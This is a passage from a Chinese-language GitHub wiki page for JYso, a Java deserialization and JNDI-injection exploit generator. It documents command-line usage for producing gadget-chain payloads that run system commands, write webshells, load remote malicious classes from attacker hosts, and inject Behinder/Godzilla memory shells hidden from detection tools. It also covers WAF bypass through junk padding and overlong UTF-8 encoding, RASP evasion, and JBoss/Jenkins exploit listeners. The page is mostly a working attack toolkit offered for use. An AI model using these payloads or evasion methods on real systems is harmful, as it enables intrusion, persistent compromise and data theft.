 -f,--file &lt;arg&gt;                             将输出写入 FileOutputStream（指定文件名）
 -g,--gadget &lt;arg&gt;                           Java deserialization gadget
 -gen,--gen-mem-shell                        将内存 Shell 类写入文件
 -gzk,--godzilla-key &lt;arg&gt;                   Godzilla key,default [key]
 -h,--hide-mem-shell                         对检测工具隐藏内存外壳（类型2仅支持SpringControllerMS）
 -hk,--header-key &lt;arg&gt;                      MemoryShell 标头检查，请求标头密钥，默认 [Referer]
 -ht,--hide-type &lt;arg&gt;                       隐藏内存shell，输入1：write /jre/lib/charsets.jar 2：write /jre/classes/
 -hv,--header-value &lt;arg&gt;                    MemoryShell 标头检查,请求标头值,默认 [https://QI4L.cn/]
 -i,--inherit                                是否让payload继承AbstractTranslet（低版本的JDK如1.6应该继承）
 -mcl,--mozilla-class-loader                 在 TransformerUtil 中使用 org.mozilla.javascript.DefiningClassLoader
 -n,--gen-mem-shell-name &lt;arg&gt;               内存外壳类文件名
 -ncs,--no-com-sun                           强制使用 org.apache.XXX.TemplatesImpl 而不是 com.sun.org.apache.XXX.TemplatesImpl
 -o,--obscure                                使用反射绕过RASP
 -p,--parameters &lt;arg&gt;                       Gadget parameters
 -pw,--password &lt;arg&gt;                        Behinder 或 Godzilla 密码，默认 [p@ssw0rd]
 -rh,--rhino                                 使用Rhino Engine 把内存马代码转换为JS
 -u,--url &lt;arg&gt;                              MemoryShell绑定url模式，默认[/QI4L]
 -utf,--utf8-Overlong-Encoding               UTF-8 Overlong Encoding Bypass waf
 -y,--ysoserial &lt;arg&gt;                        Java deserialization


Recommended Usage: -y -g [payload] -p '[command]' -dt 1 -dl 50000 -o -i -f evil.ser
If you want your payload being extremely short，you could just use:
java -jar JYso-[version].jar -y -g [payload] -p '[command]' -i -f evil.ser
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div><div class="snippet-clipboard-content notranslate position-relative overflow-auto"><div class="zeroclipboard-container position-absolute right-0 top-0">
  </div></div>
<div class="markdown-heading"><h2 class="heading-element">1.5.1 针对 TemplatesImpl</h2><a id="user-content-151-针对-templatesimpl" class="anchor" aria-label="Permalink: 1.5.1 针对 TemplatesImpl" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#151-针对-templatesimpl"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>原版仅使用了 Runtime 的命令执行方式，这里对其进行深度的扩展，并植入了多种内存马的功能。</p>
<div class="markdown-heading"><h2 class="heading-element">1.5.2 针对 ChainedTransformer</h2><a id="user-content-152-针对-chainedtransformer" class="anchor" aria-label="Permalink: 1.5.2 针对 ChainedTransformer" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#152-针对-chainedtransformer"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><ul>
<li>CommonsCollections1</li>
<li>CommonsCollections5</li>
<li>CommonsCollections6</li>
<li>CommonsCollections7</li>
<li>CommonsCollections9</li>
<li>CommonsCollectionsK3</li>
<li>CommonsCollectionsK4</li>
<li>commonscollectionsK5</li>
</ul>
<p>本项目为其拓展了除了 Runtime 执行命令意外的多种利用方式，具体如下：</p>
<ul>
<li>TS ：Thread Sleep - 通过 <code>Thread.sleep()</code> 的方式来检查是否存在反序列化漏洞，使用命令：<code>TS-10</code>
</li>
<li>RC ：Remote Call - 通过 <code>URLClassLoader.loadClass()</code> 来调用远程恶意类并初始化，使用命令：<code>RC-http://xxxx.com/evil.jar#EvilClass</code>
</li>
<li>WF ：Write File - 通过 <code>FileOutputStream.write()</code> 来写入文件，使用命令：<code>WF-/tmp/shell#d2hvYW1p</code>
</li>
<li>PB ：ProcessBuilder 通过 <code>ProcessBuilder.start()</code> 来执行系统命令，使用命令 <code>PB-lin-d2hvYW1p</code> / <code>PB-win-d2hvYW1p</code>分别在不同操作系统执行命令</li>
<li>SE ：ScriptEngine - 通过 <code>ScriptEngineManager.getEngineByName('js').eval()</code> 来解析 JS 代码调用 Runtime 执行命令，使用命令 <code>SE-d2hvYW1</code>
</li>
<li>DL ：DNS LOG - 通过 <code>InetAddress.getAllByName()</code> 来触发 DNS 解析，使用命令 <code>DL-xxxdnslog.cn</code>
</li>
<li>HL ：HTTP LOG - 通过 <code>URL.getContent()</code> 来触发 HTTP LOG，使用命令 <code>HL-http://xxx.com</code>
</li>
<li>BC ：BCEL Classloader - 通过 <code>..bcel...ClassLoader.loadClass().newInstance()</code> 来加载 BCEL 类字节码，使用命令 <code>BC-$BCEL$xxx</code>，也可以使用 <code>BC-EX-TomcatEcho</code> 或 <code>BC-LF-/tmp/aaa.class</code> 来执行高级功能</li>
<li>JD ：JNDI Lookup - 通过 <code>InitialContext.lookup()</code> 来触发 JNDI 注入，使用命令 <code>JD-ldap://xxx/xx</code>
</li>
<li>其他：普通命令执行 - 通过 <code>Runtime.getRuntime().exec()</code> 执行系统命令，使用命令 <code>whoami</code>
</li>
</ul>
<p>这里需要注意的是，使用 PB 执行系统命令、WF 写入文件的内容、SE 执行命令时，为了防止传参错误，需要对传入的命令使用
base64 编码。</p>
<p>除了上面的利用，项目也通过 ScriptEngineManager 执行 JS 的方式支持了 <code>EX-</code> 的写法，也就是说针对 ChainedTransformer 利用方式也可以打入内存马或回显。</p>
<p><strong>命令执行示例</strong>：</p>
<p><strong>JNDI中同理</strong></p>
<div class="highlight highlight-source-java notranslate position-relative overflow-auto"><pre><span class="pl-s1">ldap</span>:<span class="pl-c">//127.0.0.1:1389/Deserialization/CommonsCollections1/command/Base64/[base64_encoded_DL-xxx.org])</span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><strong>命令执行示例</strong>:</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsCollections1 -p PB-lin-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><strong>DNSLOG示例</strong>：</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsCollections1 -p <span class="pl-s"><span class="pl-pds">'</span>DL-xxx.org<span class="pl-pds">'</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><strong>脚本引擎解析 JS 代码示例</strong>：</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsCollections1 -p <span class="pl-s"><span class="pl-pds">'</span>SE-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==<span class="pl-pds">'</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><strong>文件写入示例</strong>：</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsCollections1 -p <span class="pl-s"><span class="pl-pds">'</span>WF-/tmp/1.jsp#PCVAcGFnZSBwYWdlR.....<span class="pl-pds">'</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><strong>触发 JNDI 查询注入示例</strong>：</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsCollections1 -p <span class="pl-s"><span class="pl-pds">'</span>JD-ldap://127.0.0.1:1389/Basic/Command/Base64/b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==<span class="pl-pds">'</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p><strong>普通命令执行示例</strong>：</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsCollections1 -p <span class="pl-s"><span class="pl-pds">'</span>open -a Calculator.app<span class="pl-pds">'</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><div class="markdown-heading"><h1 class="heading-element">1.6 任意自定义代码</h1><a id="user-content-16-任意自定义代码" class="anchor" aria-label="Permalink: 1.6 任意自定义代码" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#16-任意自定义代码"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>如果你不想使用本项目中提供的恶意逻辑，也不想执行命令，可以通过自定义代码的形式，自定义代码将会在目标服务器通过 ClassLoader
并使用了字节码缩短技术，减少Payload体积</p>
<p>示例：</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsCollections3 -p LF-/tmp/evil.class</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><div class="markdown-heading"><h1 class="heading-element">1.7 URLDNS 探测目标类</h1><a id="user-content-17-urldns-探测目标类" class="anchor" aria-label="Permalink: 1.7 URLDNS 探测目标类" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#17-urldns-探测目标类"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>为了解决有反序列化利用点但是无链可用的状态，本项目提供了基于 URLDNS 探测目标类的功能。这条链会根据目标环境中不同的类是否存在来判断系统环境、依赖版本，主要包含如下表格中的内容：</p>

DNSLOG 关键字 | 对应链 | 关键类 | 备注
-- | -- | -- | --
cc31or321cc322 | CommonsCollections13567 | org.apache.commons.collections.functors.ChainedTransformerorg.apache.commons.collections.ExtendedProperties$1 | CommonsCollections1/3/5/6/7需要<=3.2.1版本
cc40cc41 | CommonsCollections24 | org.apache.commons.collections4.functors.ChainedTransformerorg.apache.commons.collections4.FluentIterable | CommonsCollections2/4链需要4-4.0版本
cb17cb18xcb19x | CommonsBeanutils2 | org.apache.commons.beanutils.MappedPropertyDescriptor$1org.apache.commons.beanutils.DynaBeanMapDecorator$MapEntryorg.apache.commons.beanutils.BeanIntrospectionData | 1.7x-1.8x为-34908509990415929621.9x为-2044202215314119608
c3p092xc3p095x | C3P0 | com.mchange.v2.c3p0.impl.PoolBackedDataSourceBasecom.mchange.v2.c3p0.test.AlwaysFailDataSource | 0.9.2pre2-0.9.5pre8为73871084369344141040.9.5pre9-0.9.5.5为7387108436934414104
ajw | AspectJWeaver | org.aspectj.weaver.tools.cache.SimpleCache | AspectJWeaver,需要cc31
bsh20b4bsh20b5bsh20b6 | bsh | bsh.CollectionManager$1bsh.engine.BshScriptEnginebsh.collection.CollectionIterator$1 | 2.0b4为49499395766067918092.0b5为40414287890135173682.0.b6无法反序列化
groovy1702311groovy24xgroovy244 | Groovy | org.codehaus.groovy.reflection.ClassInfo$ClassInfoSetgroovy.lang.Tuple2org.codehaus.groovy.runtime.dgm$1170 | 2.4.x为-81379499077336466442.3.x为1228988487386910280
becl | Becl | com.sun.org.apache.bcel.internal.util.ClassLoader | JDK<8u251
Jdk7u21 | Jdk7u21 | com.sun.corba.se.impl.orbutil.ORBClassLoader | JDK<=7u21
JRE8u20 | JRE8u20 | javax.swing.plaf.metal.MetalFileChooserUI$DirectoryComboBoxModel$1 | 7u25<=JDK<=8u20这个检测不完美,8u25版本以及JDK<=7u21会误报可综合Jdk7u21来看
linuxwindows | winlinux | sun.awt.X11.AwtGraphicsConfigDatasun.awt.windows.WButtonPeer | windows/linux版本判断
jackson2100 | jackson | com.fasterxml.jackson.databind.node.NodeSerialization |  
ROME | ROME | com.sun.syndication.feed.impl.ToStringBeancom.rometools.rome.feed.impl.ObjectBean |  
SpringAOP | fastjon jackson | org.springframework.aop.target.HotSwappableTargetSource.HotSwappableTargetSource |  
fastjson | fastjon | com.alibaba.fastjson.JSONArray |  
  | all |   | 全部检测


<p>本项目参考了 kezibei 师傅的 URLDNS 项目，实际情况可能有如下几种情况导致问题：</p>
<ul>
<li>反序列时遇到黑名单，可能导致后面的类的 dnslog 出不来；</li>
<li>反序列化流程中由于种种情况报错可能导致出不来。</li>
</ul>
<p>因此这里还是提供了 all/common/指定类 三种探测方式：</p>
<ul>
<li>all：探测全部的类；</li>
<li>common：探测不常在黑名单中的 CommonsBeanutils2/C3P0/AspectJWeaver/bsh/winlinux；</li>
<li>指定类：使用对应链中的关键字 CommonsCollections24:xxxx.dns.log 。</li>
</ul>
<p>示例：<code>all:xxx.dns.log</code></p>
<p>Base64编码all:dnslog地址，即可</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g URLDNS -p <span class="pl-s"><span class="pl-pds">'</span>all:xxx.dns.log<span class="pl-pds">'</span></span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><pre><span class="pl-s1">ldap</span>:<span class="pl-c">//127.0.0.1:1389/Deserialization/URLDNS/command/Base64/[base64_encoded_all:xxxxxx.dns.log])</span></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div><div class="markdown-heading"><h1 class="heading-element">1.8 其他利用链的拓展</h1><a id="user-content-18-其他利用链的拓展" class="anchor" aria-label="Permalink: 1.8 其他利用链的拓展" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#18-其他利用链的拓展"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>对于 BeanShell1 及 Clojure 这两个基于脚本语言解析的漏利用方式。</p>
<p>本项目为这两条利用链拓展了除了 Runtime 执行命令意外的多种利用方式，具体如下：</p>
<ul>
<li>TS ：Thread Sleep - 通过 <code>Thread.sleep()</code> 的方式来检查是否存在反序列化漏洞，使用命令：<code>TS-10</code>
</li>
<li>RC ：Remote Call - 通过 <code>URLClassLoader.loadClass()</code> 来调用远程恶意类并初始化，使用命令：<code>RC-http://xxxx.com/evil.jar#EvilClass</code>
</li>
<li>WF ：Write File - 通过 <code>FileOutputStream.write()</code> 来写入文件，使用命令：<code>WF-/tmp/shell#123</code>
</li>
<li>其他：普通命令执行 - 通过 <code>ProcessBuilder().start()</code> 执行系统命令，使用命令 <code>whoami</code>
</li>
</ul>
<p>与之前的扩展类似，这里也不放截图了。</p>
<p>对于 BeanShell1，还通过 ScriptEngineManager 执行 JS 的方式支持回显或内存马的打入。使用方式同上：<code>EX-</code></p>
<div class="markdown-heading"><h1 class="heading-element">1.9 流量层面</h1><a id="user-content-19-流量层面" class="anchor" aria-label="Permalink: 1.9 流量层面" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#19-流量层面"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>对于冰蝎和哥斯拉，他们自己在流量和Java层都有很多可以提取的特征，这里没有办法去管控，需要各位自行去魔改，其实也并不难。本项目把一些大家实现的比较类似的一些特征进行了去除。</p>
<p>在一些情况下，流量层的 WAF 会在对流量数据包解析时对关键字、关键特征进行匹配，例如反序列化流量包中出现的一些关键类的包名、类名，但是流量设备受限于性能影响，不会无限制的解析请求包，可能会影响到实际业务，因此一般会有解析的<code>时间</code>
上或<code>长度</code>上的阈值，超过该阈值，将放弃检查。</p>
<p>因此本项目添加了为反序列化数据添加脏数据用来绕过流量层面的 WAF 的功能，在生成反序列化数据时，指定 -dt 参数，即可根据不同类型生成封装后的带有随机脏字符的反序列化数据包。</p>
<p>例如：</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsBeanutils1 -p <span class="pl-s"><span class="pl-pds">'</span>EX-MS-TEXMSFromThread<span class="pl-pds">'</span></span> -dt 1 -dl 50000</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p>可以生成填充了 50000 个脏字符的序列化数据</p>
<p>通过UTF编码对原始序列化数据中 TC_CLASSDESC、TC_PROXYCLASSDESC、TC_STRING 这些强特征来3字节加密</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -y -g CommonsBeanutils1 -p <span class="pl-s"><span class="pl-pds">'</span>EX-MS-TEXMSFromThread<span class="pl-pds">'</span></span> -utf</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><div class="markdown-heading"><h1 class="heading-element">2.0 RASP 层面</h1><a id="user-content-20-rasp-层面" class="anchor" aria-label="Permalink: 2.0 RASP 层面" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#20-rasp-层面"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>对于漏洞执行常使用的 Runtime、URLClassLoader 等，很多 RASP 都进行了 Hook，在攻击时可能会被拦截，这里我使用了一些反射调用 native 方法之类的技术去尝试 RASP
的防御，具体的技术实现就不细说了，感兴趣的朋友可以反编译 jar 包查看相关代码。 可以使用 -o 参数指定使用绕过 RASP 的相关技术。</p>
<p>目前已支持动态生成混淆的类名，不存在任何 <code>qi4l</code> 关键字。</p>
<div class="markdown-heading"><h1 class="heading-element">2.1 Exploit</h1><a id="user-content-21-exploit" class="anchor" aria-label="Permalink: 2.1 Exploit" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#21-exploit"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><p>除了单独的参数外，其余参数与 payload 的参数保持一致</p>
<ul>
<li>JBoss</li>
<li>JenkinsCLI</li>
<li>JenkinsListener</li>
<li>JenkinsReverse</li>
<li>JMXInvokeMBean</li>
<li>JRMPClassLoadingListener</li>
<li>JRMPClient</li>
<li>JRMPListener</li>
<li>JSF</li>
<li>RMIBindExploit</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>java -cp JYso-[version].jar -y com.qi4l.jndi.exploit.JRMPListener 8888 -g CommonsCollections1 -p whoami
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><div class="markdown-heading"><h1 class="heading-element">2.2 普通命令执行</h1><a id="user-content-22-普通命令执行" class="anchor" aria-label="Permalink: 2.2 普通命令执行" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#22-普通命令执行"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div><ul>
<li>JNDI-Injection-Exploit 用法：</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>jndi:ldap://127.0.0.1:1389/[Basic or TomcatBypass ]/command/base64/[base64cmd]
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><ul>
<li>ysoserial</li>
</ul>
<div class="snippet-clipboard-content notranslate position-relative overflow-auto"><pre class="notranslate"><code>-y -g [Gadget] -p "calc" 
</code></pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><div class="markdown-heading"><h1 class="heading-element">2.3 MSF/CS 上线</h1><a id="user-content-23-msfcs-上线" class="anchor" aria-label="Permalink: 2.3 MSF/CS 上线" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#23-msfcs-上线"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></div>使用 MSF 的上线载荷配合远程 Jar 包调用完成 MSF 上线，后续可转 CS。